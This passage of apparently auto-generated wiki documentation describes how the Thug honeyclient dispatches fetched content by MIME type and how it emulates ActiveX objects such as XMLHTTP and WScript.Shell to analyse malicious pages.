    Doc -->|"write() parses via"| HTMLI
    Doc -->|"write() classifies via"| HTMLCls
    DOMImpl -->|"createHTMLElement"| HTMLElem["HTMLElement subclasses"]
    JSEng -->|"exposes 'document' object"| Doc
    HTMLElem -->|"setAttribute src/archive fetches via"| HTTPSess
    DFT -->|"window.doc.DFT back-reference"| Doc
```

Sources: [thug/DOM/W3C/HTML/HTMLDocument.py:383-469](), [thug/DOM/W3C/Core/Element.py:241-267](), [thug/DOM/W3C/Core/Document.py:168-184]()

---

## Summary Table: Core Classes

| Class | File | nodeType | Role |
|-------|------|----------|------|
| `Node` | `Core/Node.py` | (abstract) | Root of all DOM nodes; tree mutation, traversal |
| `Element` | `Core/Element.py` | `ELEMENT_NODE` | Attribute access, CSS selectors |
| `Document` | `Core/Document.py` | `DOCUMENT_NODE` | Factory methods, element lookup |
| `HTMLDocument` | `HTML/HTMLDocument.py` | `DOCUMENT_NODE` | JS `document` object; `write`, `documentMode`, cookie |
| `HTMLElement` | `HTML/HTMLElement.py` | `ELEMENT_NODE` | `innerHTML`, `dataset`, `insertAdjacentHTML` |
| `HTMLBodyElement` | `HTML/HTMLBodyElement.py` | `ELEMENT_NODE` | `innerHTML` with DFT dispatch |
| `EventTarget` | `Events/EventTarget.py` | — | `addEventListener`, `attachEvent`, `dispatchEvent` |
| `Attr` | `Core/Attr.py` | `ATTRIBUTE_NODE` | Single attribute name/value |
| `NamedNodeMap` | `Core/NamedNodeMap.py` | — | Indexed/named attribute map |
| `CharacterData` | `Core/CharacterData.py` | — | Base for `Text`, `Comment`, `CDATASection` |
| `DocumentType` | `Core/DocumentType.py` | `DOCUMENT_TYPE_NODE` | Doctype name and IDs |
| `DocumentFragment` | `Core/DocumentFragment.py` | `DOCUMENT_FRAGMENT_NODE` | Temporary detached subtree |
| `EntityReference` | `Core/EntityReference.py` | `ENTITY_REFERENCE_NODE` | HTML entity wrapper |
| `ProcessingInstruction` | `Core/ProcessingInstruction.py` | `PROCESSING_INSTRUCTION_NODE` | XML processing instruction |
| `Dataset` | `HTML/Dataset.py` | — | `data-*` attribute access |

---

# Page: MIME Content Handling

# MIME Content Handling

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [tests/functional/test_brokenurl.py](tests/functional/test_brokenurl.py)
- [tests/functional/test_image_processing.py](tests/functional/test_image_processing.py)
- [tests/functional/test_mimehandler.py](tests/functional/test_mimehandler.py)
- [tests/functional/test_screenshot.py](tests/functional/test_screenshot.py)
- [tests/samples/misc/testInsertAdjacentHTML5.html](tests/samples/misc/testInsertAdjacentHTML5.html)
- [thug/DOM/DFT.py](thug/DOM/DFT.py)
- [thug/DOM/HTTPSession.py](thug/DOM/HTTPSession.py)
- [thug/DOM/MIMEHandler.py](thug/DOM/MIMEHandler.py)
- [thug/DOM/Navigator.py](thug/DOM/Navigator.py)
- [thug/DOM/W3C/HTML/Dataset.py](thug/DOM/W3C/HTML/Dataset.py)
- [thug/DOM/W3C/HTML/HTMLBodyElement.py](thug/DOM/W3C/HTML/HTMLBodyElement.py)
- [thug/DOM/W3C/HTML/HTMLElement.py](thug/DOM/W3C/HTML/HTMLElement.py)
- [thug/DOM/Window.py](thug/DOM/Window.py)

</details>



## Purpose and Scope

This page documents the `MIMEHandler` class located at [thug/DOM/MIMEHandler.py](), which is responsible for dispatching fetched HTTP response content to the correct processing logic based on the `Content-Type` header. It covers the dispatch map, all built-in handlers, handler return value semantics, OCR integration, and the PyHooks extensibility mechanism.

This page does not cover how HTTP responses are fetched (see [4.3](#4.3)), how the browser personality affects request headers (see [5.1](#5.1)), or how analysis results are stored (see [7](#7)).

---

## Architecture Overview

`MIMEHandler` subclasses `dict`, mapping MIME type strings directly to callable handler functions. At construction time, all known MIME types are pre-populated with default handlers. When a response is fetched in `Navigator.fetch()`, the response's `Content-Type` is passed to `MIMEHandler.get_handler()`, and the returned callable is invoked with `(url, content)`.

**Diagram: MIMEHandler in the fetch pipeline**

```mermaid
flowchart TD
    A["Navigator.fetch()"] --> B["log.HTTPSession.fetch()"]
    B --> C["response content-type extracted"]
    C --> D["log.MIMEHandler.get_handler(ctype)"]
    D --> E{"handler is None?"}
    E -->|"Yes (falsy)"| F["DFT continues DOM traversal\nthug_mimehandler_hit NOT set"]
    E -->|"No (callable)"| G["handler(response.url, response.content)"]
    G --> H["response.thug_mimehandler_hit = True"]
    H --> I["DFT skips further traversal"]
```

Sources: [thug/DOM/Navigator.py:406-458](), [thug/DOM/DFT.py:1014-1021]()

---

## MIMEHandler Initialization

`MIMEHandler.__init__()` [thug/DOM/MIMEHandler.py:223-239]() executes the following steps in order:

1. Sets all MIME types from the `mimetypes` tuple to `self.passthrough`.
2. Calls `register_empty_handlers()` — overrides a small set of types with `None`.
3. Calls `register_fallback_handlers()` — maps `text/plain` and `application/octet-stream` to `handle_fallback`.
4. Calls `register_zip_handlers()`, `register_rar_handlers()`, `register_java_jnlp_handlers()`, `register_json_handlers()`, `register_image_handlers()` — each installs a dedicated handler.

The `mimetypes` tuple [thug/DOM/MIMEHandler.py:78-213]() contains approximately 130 pre-defined MIME type strings covering `application/*`, `audio/*`, `image/*`, `text/*`, `video/*`, and others.

**Diagram: MIMEHandler class and its key methods**

```mermaid
classDiagram
    class MIMEHandler {
        +dict handlers
        +bool image_ocr_enabled
        +bool image_hook_enabled
        +int mimehandler_pyhooks
        +__init__()
        +__missing__(key)
        +get_handler(key)
        +init_pyhooks()
        +register_empty_handlers()
        +register_fallback_handlers()
        +register_zip_handlers()
        +register_rar_handlers()
        +register_java_jnlp_handlers()
        +register_json_handlers()
        +register_image_handlers()
        +register_handler(mimetype, handler)
        +handle_zip(url, content)
        +handle_rar(url, content)
        +handle_java_jnlp(url, data)
        +handle_json(url, data)
        +handle_image(url, content)
        +handle_svg_xml(url, data)
        +handle_fallback(url, content)
        +passthrough(url, data)
        +perform_ocr_analysis(url, content)
        +do_perform_ocr_analysis(url, img)
    }
```

Sources: [thug/DOM/MIMEHandler.py:47-569]()

---

## Handler Return Value Semantics

The value registered for a MIME type, and the value returned by its handler, both carry meaning:

| Registered value | Handler return | Effect on analysis pipeline |
|---|---|---|
| `None` | — | Handler is falsy; `thug_mimehandler_hit` is **not** set; DFT continues processing content |
| callable | `True` | Content fully consumed; `thug_mimehandler_hit = True`; DFT skips further traversal |
| callable | `False` | Not consumed; `thug_mimehandler_hit` is **not** set; DFT continues processing content |

The check in `Navigator.fetch()` is:

```
if handler:
    handler(response.url, response.content)
    response.thug_mimehandler_hit = True
```

And the downstream check in `DFT.do_handle_form()` is:

```
if getattr(response, "thug_mimehandler_hit", False):
    return
```

The `None`-registered types (`application/hta`, `application/javascript`, `application/x-javascript`, `text/css`, `text/html`, `text/javascript`) are content types that Thug needs to process as DOM or script content — returning them to the DFT pipeline rather than terminating processing.

Sources: [thug/DOM/MIMEHandler.py:260-267](), [thug/DOM/Navigator.py:446-458](), [thug/DOM/DFT.py:1014-1021]()

---

## Built-in Handlers

### passthrough

`passthrough(url, data)` [thug/DOM/MIMEHandler.py:557-563]() simply returns `True`. It is the default handler for all known-but-uninteresting MIME types such as `application/pdf`, `audio/*`, `video/*`, and most binary formats. No content analysis or file storage is performed.

### handle_fallback

`handle_fallback(url, content)` [thug/DOM/MIMEHandler.py:301-309]() is the handler for `text/plain` and `application/octet-stream`. It iterates over all handlers in `self.handlers` (populated by `register_handler()`) and calls each in turn, returning `True` on the first success. This allows registered handlers (zip, rar) to claim content whose Content-Type is generic.

### handle_zip

`handle_zip(url, content)` [thug/DOM/MIMEHandler.py:358-422]() processes ZIP archives.

| Step | Detail |
|---|---|
| Size guard | Rejects content outside `[MIN_ZIP_FILE_SIZE=32, MAX_ZIP_FILE_SIZE=32 MB]` |
| Validation | Uses `zipfile.is_zipfile()` |
| Logging | Calls `log.ThugLogging.log_file(content, url, sampletype="ZIP")` |
| JS extraction | `.js` entries are evaluated via `window.context.eval(data)` |
| Per-entry logging | Each entry is logged via `log.ThugLogging.log_file` |
| Storage | Extracted files are stored in `{baseDir}/unzipped/{md5}` |

### handle_rar

`handle_rar(url, content)` [thug/DOM/MIMEHandler.py:424-468]() mirrors `handle_zip` for RAR archives using the `rarfile` library. Content is written to a temp file before opening. Extracted entries are logged and stored in `{baseDir}/unzipped/{md5}`.

Registered for: `application/rar`, `application/x-rar-compressed`.

### handle_java_jnlp

`handle_java_jnlp(url, data)` [thug/DOM/MIMEHandler.py:477-509]() handles Java Web Start descriptor files.

1. Parses the JNLP XML with `bs4.BeautifulSoup`.
2. Logs `[JNLP Detected]` behavior.
3. Extracts `<jar href="...">` elements.
4. Fetches each JAR URL using a `User-Agent` set to `javaWebStartUserAgent`.

Registered for: `application/x-java-jnlp-file`.

### handle_json

`handle_json(url, data)` [thug/DOM/MIMEHandler.py:534-555]() parses JSON and scans for the key `@content.downloadurl`. If found, the URL is fetched via `log.DFT.window._navigator.fetch(...)` with `redirect_type="JSON"`. Returns `True` on successful parse.

Registered for: `application/json`.

### handle_svg_xml

`handle_svg_xml(url, data)` [thug/DOM/MIMEHandler.py:511-532]() parses SVG content as XML with BeautifulSoup and evaluates any `<script>` elements found using the current `window.context`. Registered for `image/svg+xml`.

### handle_image

`handle_image(url, content)` [thug/DOM/MIMEHandler.py:311-333]() is the handler for BMP, GIF, JPEG, PNG, and TIFF images.

Execution conditions:
- `log.ThugOpts.image_processing` must be `True`
- At least one of `image_ocr_enabled` or `image_hook_enabled` must be `True`
- Content size must be ≥ `MIN_IMG_FILE_SIZE` (32 bytes)

When conditions are met:
1. If `image_ocr_enabled`: calls `perform_ocr_analysis(url, content)`.
2. If `image_hook_enabled`: calls `handle_image_hook((url, content))`.

---

## OCR Integration

`perform_ocr_analysis(url, content)` [thug/DOM/MIMEHandler.py:347-356]() and `do_perform_ocr_analysis(url, img)` [thug/DOM/MIMEHandler.py:335-345]() implement image text extraction.

**Diagram: OCR analysis flow**

```mermaid
flowchart TD
    A["handle_image()"] --> B["perform_ocr_analysis(url, content)"]
    B --> C["Image.open(BytesIO(content))"]
    C --> D["do_perform_ocr_analysis(url, img)"]
    D --> E["pytesseract.image_to_string(img)"]
    E --> F{"ocr_result non-empty?"}
    F -->|"Yes"| G["log.ThugLogging.log_image_ocr(url, ocr_result)"]
    G --> H["log.ImageClassifier.classify(url, ocr_result)"]
    F -->|"No"| I["return False"]
    D -->|"first attempt fails"| J["do_perform_ocr_analysis(url, img.convert())"]
```

`OCR_ENABLED` is set to `True` at module load [thug/DOM/MIMEHandler.py:31]() and set to `False` if either `PIL` or `pytesseract` cannot be imported [thug/DOM/MIMEHandler.py:33-37](). The instance attribute `image_ocr_enabled` is initialized from `OCR_ENABLED` in `register_image_handlers()`.

Sources: [thug/DOM/MIMEHandler.py:31-37](), [thug/DOM/MIMEHandler.py:289-356]()

---

## PyHooks Extensibility

MIMEHandler supports runtime extension via the PyHooks mechanism, controlled by a three-state flag:

| Constant | Value | Meaning |
|---|---|---|
| `MIMEHANDLER_PYHOOKS_NONE` | `0` | No pyhooks registered or needed |
| `MIMEHANDLER_PYHOOKS_REQUIRED` | `1` | Needs initialization before use |
| `MIMEHANDLER_PYHOOKS_DONE` | `2` | Already initialized |

`register_image_handlers()` sets `mimehandler_pyhooks = MIMEHANDLER_PYHOOKS_REQUIRED` [thug/DOM/MIMEHandler.py:292]() because image hook support depends on user-registered PyHooks that may not yet exist at construction time.

`get_handler(key)` [thug/DOM/MIMEHandler.py:565-569]() triggers lazy initialization:

```
def get_handler(self, key):
    if self.mimehandler_pyhooks in (MIMEHANDLER_PYHOOKS_REQUIRED,):
        self.init_pyhooks()
    return self[key.split(";")[0]]
```

`init_pyhooks()` [thug/DOM/MIMEHandler.py:241-258]():
1. Sets state to `MIMEHANDLER_PYHOOKS_DONE`.
2. Reads from `log.PyHooks.get("MIMEHandler", None)`.
3. For each `(label, hook)` pair, binds a method named `{label}_hook` onto `self`.
4. Checks specifically for `handle_image_hook` and sets `image_hook_enabled = True` if present.

**Diagram: PyHooks initialization state machine**

```mermaid
stateDiagram-v2
    [*] --> MIMEHANDLER_PYHOOKS_NONE: "__init__() completes"
    MIMEHANDLER_PYHOOKS_NONE --> MIMEHANDLER_PYHOOKS_REQUIRED: "register_image_handlers()"
    MIMEHANDLER_PYHOOKS_REQUIRED --> MIMEHANDLER_PYHOOKS_DONE: "get_handler() called → init_pyhooks()"
    MIMEHANDLER_PYHOOKS_DONE --> MIMEHANDLER_PYHOOKS_DONE: "subsequent get_handler() calls"
```

To register a custom image handler via the ThugAPI:

```python
thug.register_pyhook("MIMEHandler", "handle_image", my_hook_function)
```

The hook receives a tuple `(url, content)` as its single argument. See [tests/functional/test_image_processing.py:17]() for a working example.

Sources: [thug/DOM/MIMEHandler.py:42-44](), [thug/DOM/MIMEHandler.py:241-258](), [thug/DOM/MIMEHandler.py:289-293](), [thug/DOM/MIMEHandler.py:565-569]()

---

## `__missing__` and Key Normalization

`__missing__(key)` [thug/DOM/MIMEHandler.py:215-221]() is called when a MIME type is not found in the dict. It:
1. Strips any parameters: `text/html; charset=utf-8` → `text/html`.
2. Attempts a second lookup.
3. If still missing, logs `[MIMEHandler] Unknown MIME Type: <key>` and returns `self.passthrough`.

`get_handler(key)` also normalizes before lookup via `key.split(";")[0]`, making both paths consistent for parameterized content types.

Sources: [thug/DOM/MIMEHandler.py:215-221](), [thug/DOM/MIMEHandler.py:565-569]()

---

## Integration Points

**Diagram: MIMEHandler connections to the rest of the system**

```mermaid
flowchart LR
    subgraph "thug/DOM"
        W["Window.__init__()"]
        N["Navigator.fetch()"]
        MH["MIMEHandler\n(log.MIMEHandler)"]
    end
    subgraph "Logging"
        TL["log.ThugLogging"]
    end
    subgraph "Classification"
        IC["log.ImageClassifier"]
    end
    subgraph "PyHooks"
        PH["log.PyHooks\n['MIMEHandler']"]
    end

    W -->|"log.MIMEHandler.window = self"| MH
    N -->|"log.MIMEHandler.get_handler(ctype)"| MH
    MH -->|"log_file, log_image_ocr,\nstore_content"| TL
    MH -->|"classify(url, ocr_result)"| IC
    MH -->|"init_pyhooks() reads"| PH
    MH -->|"JAR/JSON fetch via\nlog.DFT.window._navigator.fetch()"| N
```

| Code location | Role |
|---|---|
| `Window.__init__()` [thug/DOM/Window.py:182]() | Sets `log.MIMEHandler.window = self` so handlers can access the JS execution context |
| `Navigator.fetch()` [thug/DOM/Navigator.py:446-458]() | Calls `log.MIMEHandler.get_handler(ctype)` and invokes the returned handler |
| `DFT.do_handle_form()` [thug/DOM/DFT.py:1014-1021]() | Checks `response.thug_mimehandler_hit` to skip DOM traversal of already-handled content |
| `DFT._init_pyhooks()` [thug/DOM/DFT.py:120-132]() | Uses the same PyHooks binding pattern as `MIMEHandler.init_pyhooks()` |

Sources: [thug/DOM/Window.py:182](), [thug/DOM/Navigator.py:406-458](), [thug/DOM/DFT.py:96-132](), [thug/DOM/DFT.py:1014-1021]()

---

## Complete Handler Registration Summary

| MIME type(s) | Handler | Behavior |
|---|---|---|
| `application/hta`, `application/javascript`, `application/x-javascript`, `text/css`, `text/html`, `text/javascript` | `None` | Content passes through for DFT DOM processing |
| `text/plain`, `application/octet-stream` | `handle_fallback` | Tries all registered handlers in order |
| `application/zip`, `application/x-zip-compressed` | `handle_zip` | Extracts ZIP; evaluates `.js` entries; stores all |
| `application/rar`, `application/x-rar-compressed` | `handle_rar` | Extracts RAR; stores all entries |
| `application/x-java-jnlp-file` | `handle_java_jnlp` | Parses JNLP; fetches JAR files |
| `application/json` | `handle_json` | Parses JSON; follows `@content.downloadurl` |
| `image/bmp`, `image/gif`, `image/jpeg`, `image/png`, `image/tiff` | `handle_image` | OCR + optional PyHook |
| `image/svg+xml` | `handle_svg_xml` | Parses SVG; evaluates embedded scripts |
| All other types in `mimetypes` tuple | `passthrough` | Returns `True` immediately; no analysis |
| Unknown types | `passthrough` (via `__missing__`) | Logs warning; returns `True` immediately |

Sources: [thug/DOM/MIMEHandler.py:260-299]()

---

# Page: ActiveX Object Emulation

# ActiveX Object Emulation

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [tests/Encoding/test_Encoding.py](tests/Encoding/test_Encoding.py)
- [tests/functional/test_exploits.py](tests/functional/test_exploits.py)
- [tests/samples/exploits/mimikatz.js](tests/samples/exploits/mimikatz.js)
- [tests/samples/exploits/qakbot.html](tests/samples/exploits/qakbot.html)
- [thug/ActiveX/CLSID.py](thug/ActiveX/CLSID.py)
- [thug/ActiveX/modules/MicrosoftXMLHTTP.py](thug/ActiveX/modules/MicrosoftXMLHTTP.py)
- [thug/ActiveX/modules/ScriptingFileSystemObject.py](thug/ActiveX/modules/ScriptingFileSystemObject.py)
- [thug/ActiveX/modules/System/Runtime/Serialization/Formatters/Binary/BinaryFormatter.py](thug/ActiveX/modules/System/Runtime/Serialization/Formatters/Binary/BinaryFormatter.py)
- [thug/ActiveX/modules/System/Security/Cryptography/FromBase64Transform.py](thug/ActiveX/modules/System/Security/Cryptography/FromBase64Transform.py)
- [thug/ActiveX/modules/System/Security/Cryptography/__init__.py](thug/ActiveX/modules/System/Security/Cryptography/__init__.py)
- [thug/ActiveX/modules/System/Security/__init__.py](thug/ActiveX/modules/System/Security/__init__.py)
- [thug/ActiveX/modules/System/Text/ASCIIEncoding.py](thug/ActiveX/modules/System/Text/ASCIIEncoding.py)
- [thug/ActiveX/modules/System/Text/__init__.py](thug/ActiveX/modules/System/Text/__init__.py)
- [thug/ActiveX/modules/System/__init__.py](thug/ActiveX/modules/System/__init__.py)
- [thug/ActiveX/modules/TextStream.py](thug/ActiveX/modules/TextStream.py)
- [thug/ActiveX/modules/WScriptCollection.py](thug/ActiveX/modules/WScriptCollection.py)
- [thug/ActiveX/modules/WScriptNetwork.py](thug/ActiveX/modules/WScriptNetwork.py)
- [thug/ActiveX/modules/WScriptShell.py](thug/ActiveX/modules/WScriptShell.py)
- [thug/ActiveX/modules/WScriptShortcut.py](thug/ActiveX/modules/WScriptShortcut.py)
- [thug/ActiveX/modules/WinNTSystemInfo.py](thug/ActiveX/modules/WinNTSystemInfo.py)
- [thug/ActiveX/modules/__init__.py](thug/ActiveX/modules/__init__.py)
- [thug/DOM/HTMLInspector.py](thug/DOM/HTMLInspector.py)
- [thug/DOM/JScriptEncode.py](thug/DOM/JScriptEncode.py)
- [thug/Encoding/Encoding.py](thug/Encoding/Encoding.py)
- [thug/OS/Windows.py](thug/OS/Windows.py)

</details>



This page documents the ActiveX emulation subsystem: how the CLSID/ProgID registry is structured, how objects are instantiated from JavaScript, and how each emulated object module is implemented. This subsystem is part of the broader browser emulation layer described in [Browser Emulation](#5). For how `new ActiveXObject(...)` calls are resolved within the JavaScript global context, see [Window and JavaScript Execution](#4.2).

---

## Purpose

When malicious HTML runs JavaScript such as `new ActiveXObject('Microsoft.XMLHTTP')` or `new ActiveXObject('WScript.Shell')`, Thug intercepts those calls and returns a Python-backed object that mimics the real COM component's interface. The emulation logs all interactions for behavioral analysis, feeds URLs and payloads back into the analysis pipeline, and triggers exploit-detection warnings for known-vulnerable method signatures.

---

## The CLSID Registry

The central data structure is the `CLSID` list defined in [thug/ActiveX/CLSID.py:126-]() . It is a flat Python list of dictionaries; each dictionary describes one emulated COM object class.

### Entry Schema

| Field | Python Type | Purpose |
|---|---|---|
| `id` | `tuple` of strings | One or more CLSID GUIDs in uppercase hyphenated format. Used for lookup by raw CLSID. |
| `name` | `tuple` of strings | One or more ProgID names in lowercase (e.g. `"microsoft.xmlhttp"`). Used for lookup by ProgID string. |
| `attrs` | `dict` | Property bag: maps attribute name → default value. These become the initial attribute values on the instantiated object. |
| `funcattrs` | `dict` | Setter callbacks: maps attribute name → Python function called when that attribute is assigned from JavaScript. |
| `methods` | `dict` | Method dispatch table: maps method name → Python function invoked when called from JavaScript. |

**Example — `adodb.stream` entry** [thug/ActiveX/CLSID.py:160-187]():

```
"id"       : ()
"name"     : ("adodb.stream",)
"attrs"    : { "Charset": "Unicode", "type": 1, "Position": 0, ... }
"funcattrs": { "position": AdodbStream.setPosition, "Size": AdodbStream.getSize }
"methods"  : { "Open": AdodbStream.open, "ReadText": AdodbStream.ReadText, ... }
```

An entry with an empty `id` tuple is matched only by ProgID. An entry with an empty `name` tuple is matched only by CLSID.

### Registry Overview Diagram

**CLSID.py registry structure and module binding**

```mermaid
graph TD
    CLSID["CLSID list\n(thug/ActiveX/CLSID.py)"]

    CLSID --> E1["Entry: microsoft.xmlhttp\nid: msxml2.xmlhttp, winhttp.winhttprequest.5.1\nmodule: MicrosoftXMLHTTP"]
    CLSID --> E2["Entry: wscript.shell\nmodule: WScriptShell"]
    CLSID --> E3["Entry: scripting.filesystemobject\nmodule: ScriptingFileSystemObject"]
    CLSID --> E4["Entry: adodb.stream\nmodule: AdodbStream"]
    CLSID --> E5["Entry: rds.dataspace\nid: BD96C556-...\nmodule: RDSDataSpace"]
    CLSID --> E6["Entry: wscript.network\nmodule: WScriptNetwork"]
    CLSID --> E7["Entry: acropdf.pdf\nid: CA8A9780-...\nmodule: AcroPDF"]
    CLSID --> EN["... 80+ additional entries ..."]

    E1 --> M1["thug/ActiveX/modules/MicrosoftXMLHTTP.py"]
    E2 --> M2["thug/ActiveX/modules/WScriptShell.py"]
    E3 --> M3["thug/ActiveX/modules/ScriptingFileSystemObject.py"]
    E4 --> M4["thug/ActiveX/modules/AdodbStream.py"]
    E5 --> M5["thug/ActiveX/modules/RDSDataSpace.py"]
    E6 --> M6["thug/ActiveX/modules/WScriptNetwork.py"]
```

Sources: [thug/ActiveX/CLSID.py:1-200](), [thug/ActiveX/modules/__init__.py:1-101]()

---

## Object Instantiation

When JavaScript calls `new ActiveXObject('ProgID')` or `new ActiveXObject('{CLSID}')`, the runtime calls `_ActiveXObject(window, progid_or_clsid)` (referenced from [thug/ActiveX/modules/WScriptShell.py:207]() as `ActiveX.ActiveX._ActiveXObject`). The instantiation logic performs the following steps:

**Instantiation flow**

```mermaid
flowchart TD
    JS["JavaScript:\nnew ActiveXObject('microsoft.xmlhttp')"]
    LOOKUP["Search CLSID list\nby id or name (case-insensitive)"]
    NOTFOUND["Return null / no-op stub"]
    BUILD["Build dynamic Python object:\n- copy attrs as attributes\n- bind methods as callable members\n- attach _window reference"]
    FUNCATTRS["Register funcattrs as\nproperty setter interceptors"]
    RETURN["Return object to JS context"]

    JS --> LOOKUP
    LOOKUP -->|"no match"| NOTFOUND
    LOOKUP -->|"match found"| BUILD
    BUILD --> FUNCATTRS
    FUNCATTRS --> RETURN
```

The resulting Python object is exposed to the V8 JavaScript engine. Property reads/writes and method calls on it are forwarded to the Python object, where `funcattrs` setters and `methods` functions receive the object instance as `self`.

Every method function has access to:
- `self._window` — the current `Window` instance (page 4.2)
- `self._window._navigator.fetch(url, ...)` — HTTP fetching through `Navigator`
- `self._window.url` — the page URL at time of instantiation
- `log.ThugLogging` — behavioral logging
- `log.ThugOpts` — run-time configuration

Sources: [thug/ActiveX/modules/WScriptShell.py:193-207](), [thug/ActiveX/modules/MicrosoftXMLHTTP.py:86-103]()

---

## Module Implementation Pattern

Each emulated object is implemented as a Python module under `thug/ActiveX/modules/`. The module exports plain functions (not class methods). The first argument is always `self`, which is the dynamic COM object instance.

**Property setter interception (`funcattrs`)**

When `funcattrs` maps a property name to a function, that function is called every time JavaScript assigns to that property. This is used to detect overflow attacks triggered by assigning an oversized value:

```
# In CLSID.py for DirectShow:
"attrs"    : { "data": "", "width": "1", "height": "1" }
"funcattrs": { "data": DirectShow.Setdata }
"methods"  : { "Setdata": DirectShow.Setdata }
```

`DirectShow.Setdata` is therefore callable as both `obj.Setdata(val)` and triggered automatically on `obj.data = val`. This pattern is repeated across many exploit modules including `DLinkMPEG`, `RealPlayer`, `PPlayer`, `FileUploader`, and `Domino`.

Sources: [thug/ActiveX/CLSID.py:312-350](), [thug/ActiveX/CLSID.py:960-980]()

---

## Notable Emulated Objects

### Microsoft.XMLHTTP / msxml2.xmlhttp

**ProgIDs**: `microsoft.xmlhttp`, `msxml2.xmlhttp`, `msxml2.xmlhttp.6.0`, `winhttp.winhttprequest.5.1`

**CLSID entry**: [thug/ActiveX/CLSID.py:676-731]()  
**Implementation**: [thug/ActiveX/modules/MicrosoftXMLHTTP.py]()

This is the most consequential emulated object — it is the primary mechanism through which malicious pages download additional payloads without navigating.

Key methods:

| Method | Description |
|---|---|
| `open(method, url, async, user, password)` | Stores request parameters; sets `readyState = 1` |
| `send(body)` | Executes the fetch; dispatches to Navigator; post-processes the response |
| `setRequestHeader(header, value)` | Accumulates headers in `requestHeaders` dict |
| `getResponseHeader(header)` | Returns from `responseHeaders` dict |
| `getAllResponseHeaders()` | Formats all response headers as a string |
| `abort()` | Dispatches `abort` event |
| `overrideMimeType(mime)` | Stores override for response dispatch |
| `addEventListener(type, listener)` | Binds `onXxx` attribute |
| `dispatchEvent(evt)` | Calls `onXxx` listener within V8 context |
| `setOnReadyStateChange(val)` | Stores `onreadystatechange` callback |

**`send()` response handling** [thug/ActiveX/modules/MicrosoftXMLHTTP.py:68-183]():

```mermaid
flowchart TD
    SEND["send(varBody)"]
    FETCH["_window._navigator.fetch(bstrUrl, method, headers, body)"]
    CTYPE["Determine content-type\n(mimeType override or response header)"]
    JS["contenttype contains 'javascript':\nparse into HTML, create Window + DFT, run"]
    HTML["contenttype contains 'text/html':\ncreate Window + DFT, run"]
    MIME["Other content type:\nlog.MIMEHandler.get_handler(contenttype)(url, body)"]

    SEND --> FETCH
    FETCH --> CTYPE
    CTYPE --> JS
    CTYPE --> HTML
    CTYPE --> MIME
```

Sources: [thug/ActiveX/modules/MicrosoftXMLHTTP.py:68-183]()

---

### WScript.Shell

**Registration**: imported as `WScriptShell` in CLSID.py [thug/ActiveX/CLSID.py:114]()  
**Implementation**: [thug/ActiveX/modules/WScriptShell.py]()

| Method | Behavior |
|---|---|
| `Run(command)` | Logs the command; if it contains `http`, recursively calls `_doRun` to extract and fetch embedded URLs |
| `CreateObject(progId)` | Calls `_ActiveXObject(window, progId)` — creates another COM object |
| `Environment(type)` | Returns an `_Environment` instance with an `Item()` accessor |
| `ExpandEnvironmentStrings(str)` | Expands `%VAR%` tokens using `Personality.getShellVariable()`; substitutes `{{username}}` and `{{computername}}` with random strings |
| `RegRead(key)` | Looks up `win32_registry` dict or `win32_registry_map` from [thug/OS/Windows.py:149-156]() |
| `RegWrite(key, value)` | Writes into in-memory `win32_registry` dict |
| `SpecialFolders(name)` | Returns Windows special folder paths via `Personality.getSpecialFolder()` |
| `CreateShortcut(path)` | Creates a `WScriptShortcut` object |
| `Exec(path)` | Returns a `WScriptExec` stub |
| `Sleep(ms)` | `time.sleep(ms * 0.001)` |

`_doRun` [thug/ActiveX/modules/WScriptShell.py:52-135]() iterates through a command string, extracts `http://...` URLs, fetches each via `_window._navigator.fetch()`, logs the result with MD5/SHA-256 hashes, and recursively processes downloaded content.

Sources: [thug/ActiveX/modules/WScriptShell.py](), [thug/OS/Windows.py:149-156]()

---

### Scripting.FileSystemObject

**Implementation**: [thug/ActiveX/modules/ScriptingFileSystemObject.py]()

| Method | Behavior |
|---|---|
| `OpenTextFile(path, mode, flag)` | Looks up `log.TextFiles[path]`; creates a `TextStream` and stores it |
| `CreateTextFile(filename)` | Creates a `TextStream` and sets `_filename` |
| `FileExists(path)` | Checks `win32_files` tuple and `log.TextFiles` dict |
| `FolderExists(folder)` | Checks `win32_folders` tuple from [thug/OS/Windows.py:140-145]() |
| `GetSpecialFolder(arg)` | Maps 0→`%windir%`, 1→`%SystemRoot%\system32`, 2→`%TEMP%` |
| `BuildPath(a, b)` | Returns `"{a}\\{b}"` |
| `CopyFile(src, dst)` | Copies `log.TextFiles[src]` to `log.TextFiles[dst]` |
| `MoveFile(src, dst)` | Moves entry within `log.TextFiles` |
| `DeleteFile(path)` | Logs the call; no-op |
| `GetTempName()` | Returns random 8-character alphanumeric string |
| `GetFile(path)` | Returns a `File` object |
| `CreateFolder(path)` | Returns a `Folder` object |

Sources: [thug/ActiveX/modules/ScriptingFileSystemObject.py]()

---

### TextStream

**Implementation**: [thug/ActiveX/modules/TextStream.py]()

`TextStream` is a Python class returned by `OpenTextFile` and `CreateTextFile`. It tracks content in a list of strings (`stream`) with line/column position cursors.

| Member | Purpose |
|---|---|
| `Write(str)`, `WriteLine(str)`, `WriteBlankLines(n)` | Append text to the stream |
| `Read(n)`, `ReadLine()`, `ReadAll()` | Read from current position |
| `AtEndOfLine`, `AtEndOfStream` | Position predicates |
| `Skip(n)`, `SkipLine()` | Advance position |
| `Close()` | Joins all lines; logs via `log_location` and `TextClassifier.classify`; writes to disk if `file_logging` is enabled |
| `Line`, `Column` | Current write position properties |

`Close()` is the primary analysis point: all accumulated content is hashed (MD5, SHA-256) and submitted for classification [thug/ActiveX/modules/TextStream.py:141-182]().

Sources: [thug/ActiveX/modules/TextStream.py]()

---

### WScript.Network

**Implementation**: [thug/ActiveX/modules/WScriptNetwork.py]()

Returns fabricated network information to prevent evasion techniques that probe network topology.

| Method | Behavior |
|---|---|
| `GetUserName()` | Expands `%USERNAME%` via `ExpandEnvironmentStrings` |
| `GetUserDomain()` | Expands `%USERDOMAIN%` |
| `GetComputerName()` | Expands `%COMPUTERNAME%` |
| `EnumNetworkDrives()` | Returns a `WshCollection` with 2 random drive mappings |
| `EnumPrinterConnections()` | Returns a `WshCollection` with known + random printers |

Sources: [thug/ActiveX/modules/WScriptNetwork.py]()

---

### WinNTSystemInfo

**Implementation**: [thug/ActiveX/modules/WinNTSystemInfo.py]()

All four methods return randomly generated strings of 6–10 characters to defeat fingerprinting:

| Method | Returns |
|---|---|
| `GetComputerName()` | Random alphanumeric string |
| `GetDomainName()` | Random alphanumeric string |
| `GetPDC()` | Random alphanumeric string |
